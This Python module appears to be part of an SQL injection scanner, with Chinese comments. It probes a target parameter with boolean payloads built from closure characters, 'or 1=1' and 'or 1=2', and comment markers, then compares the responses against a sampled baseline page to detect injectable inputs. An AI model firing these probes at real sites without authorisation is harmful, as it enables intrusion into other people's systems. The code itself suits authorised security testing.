from difflib import SequenceMatcher
from SQL.input_processing import send
from SQL.SQL_check.WAF_cheak import WAF_cheak
from SQL.input_processing import input_process

CLOSURES = ["", "'", '"', ")", "')", '")', "'))", "%'"]
COMMENTS = ["-- ", "#"]

def boolean_base(request_full):
    """闭合条件的尝试"""
    #基准页采样，动态测出长度容差与相似度下限
    base, tol_len, min_sim = noise_base(request_full)
    if base is None:
        print("[-] 基准请求失败，请检查格式")
        return False
    print(f"[*] 基准页{len(base.text)}字节,动态阈值:长度±{tol_len},相似度≥{min_sim:.4f}")

    #闭合尝试
    for c in CLOSURES:
        for cm in COMMENTS:
            r_t = send(request_full, f"1{c} or 1=1 {cm}")
            r_f = send(request_full, f"1{c} or 1=2 {cm}")
            #WAF检测
            r_t_b = WAF_cheak(r_t)
            r_f_b = WAF_cheak(r_f)
            if r_t_b == True or r_f_b == True:
                print("[-] 存在WAF防御，检测失败")
            if r_t is None or r_f is None:
                continue

            if same_page(r_f, base, tol_len, min_sim) and not same_page(r_t, base, tol_len, min_sim):
                print(f"[+差分注入+] 存在SQL注入,闭合为{c},注释符为{cm}")
                return True

    print("[-差分注入-] 未检测到SQL注入")
    return False

def noise_base(request_full, times=3):
    """采样基准页，测出页面自身波动，返回(基准页, 长度容差, 相似度下限)"""
    samples = []
    for _ in range(times):
        r = send(request_full, "1")
        if r is not None:
            samples.append(r)
    if not samples:
        return None, 20, 0.98

    base = samples[0]
    #采样不足两次，测不出波动，退回默认阈值
    if len(samples) < 2:
        print("[-差分注入-] 基准页采样不足,使用默认阈值")
        return base, 20, 0.98

    #长度容差=实测最大波动，相似度下限=实测最低相似度；页面稳定时即为0和1.0(严格比对)
    tol_len = max(len(s.text) for s in samples) - min(len(s.text) for s in samples)
    min_sim = min(SequenceMatcher(None, base.text, s.text).ratio() for s in samples)
    return base, tol_len, min_sim

def same_page(a, b, tol_len=20, min_sim=0.98):
    """判断两个响应是否为同一页面:状态码->长度->正文相似度"""
    if a is None or b is None:
        return False
    if a.status_code != b.status_code:
        return False
    la, lb = len(a.text), len(b.text)
    if abs(la - lb) > tol_len:
        return False
    return SequenceMatcher(None, a.text, b.text).ratio() >= min_sim

